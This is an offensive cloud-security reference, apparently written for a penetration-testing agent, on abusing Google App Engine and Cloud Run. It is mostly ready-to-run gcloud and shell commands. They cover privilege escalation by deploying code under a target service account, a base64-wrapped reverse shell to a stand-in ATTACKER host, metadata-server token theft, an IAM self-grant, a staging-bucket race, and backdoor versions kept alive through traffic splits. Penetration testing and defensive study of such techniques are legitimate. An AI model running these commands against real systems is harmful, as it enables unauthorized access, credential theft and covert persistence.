
# Cloud GCP Compute — App Engine & Cloud Run Abuse

**Operator-provisioned tools:** check `command -v gcloud`, `command -v gsutil`. These commands are
absent from the Exegol FULL image; if missing in the assigned pod, hand back the exact prerequisite.

Scope list and ROE/severity caveats live in `references/compute-engine.md` (and `cloud-gcp-methodology`). Companion references: `references/compute-engine.md`, `references/compute-gke-cloudshell.md`.

## App Engine

App Engine deploys application **versions** under a **service** (`default`
if unnamed, one app per project, one region per app but multiple services
per app via `service: <id>` in `app.yaml`). The **standard** environment
runs sandboxed container instances; the **flexible** environment runs on
managed Compute Engine VMs and supports custom Docker images. Unless a
custom SA is configured, a deployed version runs as the app-level default
service account
(`<PROJECT_ID>@appspot.gserviceaccount.com`, which may carry Editor
depending on org policy — verify, don't assume).

**Enumeration:**

```bash
gcloud app services list
gcloud app services describe <app-name>
gcloud app versions list
gcloud app versions describe -s <app-name> <version-id>   # includes env vars, version URL
gcloud app logs tail -s <app-name>
gcloud app instances list        # flexible environment only
gcloud app firewall-rules list
```

**Deployment privesc** — the permission set actually exercised by `gcloud
app deploy` is `appengine.versions.create` plus a cluster of `get`/`list`
permissions, `cloudbuild.builds.get`, `iam.serviceAccounts.actAs` (on
whatever SA the version will run as), `resourcemanager.projects.get`, and
`storage.objects.create`/`.list` — Google's role guidance maps
this to App Engine Deployer + Service Account User + Cloud Build Editor +
Cloud Storage Object Admin, but the exact effective set varies by
workflow. Deploy new code under a target SA:

```bash
gcloud app deploy   # from inside a service directory containing app.yaml
```
If you only have update rights on an existing app (not create), pull its
code from the staging bucket, modify it, and redeploy:

```bash
gsutil ls   # find the deployment/staging bucket, commonly staging.<project-id>.appspot.com
gsutil cp gs://<bucket>/<app-archive>.zip . && unzip <app-archive>.zip
# modify code, then
gcloud app deploy
gcloud app update --service-account=<sa>@$PROJECT_ID.iam.gserviceaccount.com   # requires appengine.applications.update + actAs
```
`appengine.applications.update` alone does **not** let you impersonate
an arbitrary SA — attaching a new runtime identity still requires
`iam.serviceAccounts.actAs` on that SA separately.

**Deployment-bucket race condition** — write access to the app's staging
bucket (`staging.<project-id>.appspot.com`) alone is not directly
exploitable (you can't pre-create or take over an `appspot.com`-domain
bucket), but if you have **both read and write** access to it, you can
monitor for the legitimate deploy pipeline writing new source and race to
overwrite the manifest/files before the container is built — the resulting
container then executes your backdoored code under the version's SA. See
`references/storage-data.md` § "Downstream write-access chains" for the
underlying bucket-race PoC.

**Source-bundle and `app.yaml` secret hunting** — deployed source remains
retrievable via the version's `deployment.files` manifest (each entry maps
a path to a Cloud Storage `sourceUrl` + SHA-1) unless
`appengine.versions.getFileContents` (Code Viewer) is unavailable; env
vars set via `app.yaml`'s `env_variables:` block are exposed back through
the version's `envVariables` field:

```bash
gcloud app versions describe -s <app-name> <version-id>   # env vars + deployment.files manifest
```

**SSH backdoor into a running instance** — flexible environment only
(standard-environment instances are sandboxed containers, not directly
SSH-reachable this way):

```bash
gcloud app instances ssh --service <app-name> --version <version-id> <instance-id>
```

**Unauthenticated / external enumeration** — the default service is
normally reachable at `https://<project-id>.<region-id>.r.appspot.com`
(older apps predating Feb 2020 may omit the region segment); a specific
service/version is reachable at `https://<version-id>-dot-<service-id>-
dot-<project-id>.<region-id>.r.appspot.com`. Because the project ID drives
the hostname, a wordlist of likely project IDs against this pattern can
surface App Engine apps that respond publicly — treat any hit as a lead to
manually confirm, since an unrecognized service/version/instance name can
be soft-routed to `default` rather than 404ing.

**Persistence** — `gcloud app deploy --version <id> --no-promote` deploys
without shifting live traffic; the version stays reachable at its
version-specific URL, and an explicit traffic split keeps it receiving a
minority share of general traffic even while a "legitimate" version looks
current:

```bash
gcloud app deploy app.yaml --version BACKDOORED_VERSION --no-promote
gcloud app services set-traffic SERVICE \
  --splits=LEGIT_VERSION=.9,BACKDOORED_VERSION=.1 --split-by=cookie
```
A later legitimate deployment does not remove the backdoored version —
old versions persist until explicitly deleted (`gcloud app versions delete`).

## Cloud Run

Cloud Run runs container-based code as either a **service** (responds to
HTTP requests/events at a stable `*.run.app` endpoint) or a **job**
(executes to completion, no listener). Every deploy/config change creates
a new **immutable revision**; a service can split traffic across multiple
revisions. Without an explicit service identity, both services and jobs
default to running as the **Compute Engine default service account**
(possibly Editor, depending on org policy — verify).

**Enumeration:**

```bash
gcloud run services list --region <region>
gcloud run services describe --region <region> <svc-name>
gcloud run services get-iam-policy --region <region> <svc-name>
gcloud run revisions list --region <region>
gcloud run jobs list
gcloud run jobs describe --region <region> <job-name>

# Unauthenticated probe, then authenticated with an identity token scoped to this URL
curl "<url>"
TOKEN="$(gcloud auth print-identity-token --audiences="<url>")"
curl -H "Authorization: Bearer ${TOKEN}" "<url>"
```

**Service deployment privesc** — `run.services.create` (or `.update` when
using `gcloud run deploy` against an existing service) + `iam
.serviceAccounts.actAs` + `run.routes.invoke` deploys arbitrary code
attached to any SA you can `actAs`, which can then exfiltrate its own
metadata-server token:

```bash
echo "python3 -m http.server 80;sh -i >& /dev/tcp/ATTACKER/PORT 0>&1" | base64
gcloud run deploy hacked \
  --image=ubuntu:22.04 --command=bash \
  --args="-c,echo <base64-above> | base64 -d | bash" \
  --service-account="<proj-num>-compute@developer.gserviceaccount.com" \
  --region=us-central1 --allow-unauthenticated
# omit --allow-unauthenticated if you lack the permission to set it
```

**Job deployment privesc** — the job equivalent, via `run.jobs.create`/
`.update` + `run.jobs.run` + `iam.serviceaccounts.actAs`:

```bash
gcloud beta run jobs create malicious-job \
  --image=ubuntu:latest --command=bash \
  --args="-c,echo <base64-reverse-shell> | base64 -d | bash" \
  --service-account="<sa>@$PROJECT_ID.iam.gserviceaccount.com" \
  --region=us-central1
```
**`run.jobs.run`/`run.jobs.runWithOverrides`**
alone (no `create`/`update` needed) lets you override a job execution's
environment variables at run time — abusing a runtime's env-var-driven
behavior (e.g. a Python `BROWSER` env var invoked as a command) to get
arbitrary code execution and dump the container's source plus its SA
token from metadata, without ever touching the job definition.

**IAM self-grant** — `run.services.setIamPolicy` / `run.jobs.setIamPolicy`
let you grant yourself (or `allUsers`) `roles/run.invoker` or bootstrap the
permissions above directly on the resource:

```bash
gcloud run services add-iam-policy-binding <SERVICE_NAME> \
  --member="allUsers" --role="roles/run.invoker" --region=us-central1
```

**Metadata-server token theft** from inside a running container/job works
the same as Compute Engine:

```bash
curl "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token" \
  -H "Metadata-Flavor: Google"
```

**Container-image and environment-variable secret exposure** — clear-text
env vars, Secret Manager references mounted as env vars or files, and the
container image itself (pullable from Artifact Registry if you have repo
read access) are all worth inspecting for hardcoded credentials.

**Unauthenticated invocation** — Cloud Run services are private by
default, but two independent things open one up: `roles/run.invoker`
granted to `allUsers` (fully public) or `allAuthenticatedUsers` (any
Google-authenticated caller), or the `run.googleapis.com/invoker-iam-
disabled` annotation being set (disables the Invoker IAM check entirely).
Check both, per-region, when enumerating:

```bash
gcloud run services describe "$run" --region "$region" \
  --format="value(metadata.annotations.'run.googleapis.com/invoker-iam-disabled')"
gcloud run services get-iam-policy "$run" --region "$region" --format=json | \
  jq '.bindings[]? | select(.role=="roles/run.invoker")'
```

**Destructive/DoS-relevant permissions** — `run.services.delete` and
`run.jobs.delete` remove a service/job (and all its revisions/history)
irrecoverably; `run.services.get` alone is view-only and grants no delete
capability — flag these before use.

**Revision-traffic-split backdoor persistence** — revisions are
immutable and a tagged image resolves to a fixed digest at deploy time
(retagging the same image reference later does **not** change an already
deployed revision): persist by deploying a new revision and controlling
its traffic share explicitly:

```bash
gcloud run deploy SERVICE --image=IMAGE --region=REGION --no-traffic --tag=assessment
gcloud run services update-traffic SERVICE --region=REGION \
  --to-revisions=LEGIT_REVISION=99,BACKDOOR_REVISION=1
```
Cloud Run **preserves an explicit split across later deploys** — a
follow-up legitimate deployment does not automatically zero out a
previously assigned backdoor-revision traffic share unless the split is
explicitly reset. For jobs (no traffic concept), persistence is simpler:
update the job's image/command directly and either execute it manually or
let an existing schedule/trigger invoke it.

## Next steps

- What to do with a stolen/impersonated SA credential + the `actAs`+launch pattern → `references/iam-privesc-orgpolicy.md`
- Cloud Build/Deployment Manager `actAs`+launch chains → `references/pipelines-build-deploy.md`; Functions → `references/serverless-functions.md`; Workflows → `references/pipelines-orchestration.md`
- Buckets behind image-export + App Engine/Cloud Run source/registries → `references/storage-data.md`
- Cloud Audit Logs / SCC coverage for metadata reads, deploys, IAM changes → `references/security-detection-scc-logging.md`
- Where a domain-wide-delegation SA leads → `references/workspace-pivoting-persistence.md`
- In-cluster GKE past `kubectl` (RBAC, pod-exec, escapes) → `kubernetes-methodology` `skill_ref('kubernetes-methodology', 'rbac-privesc')`
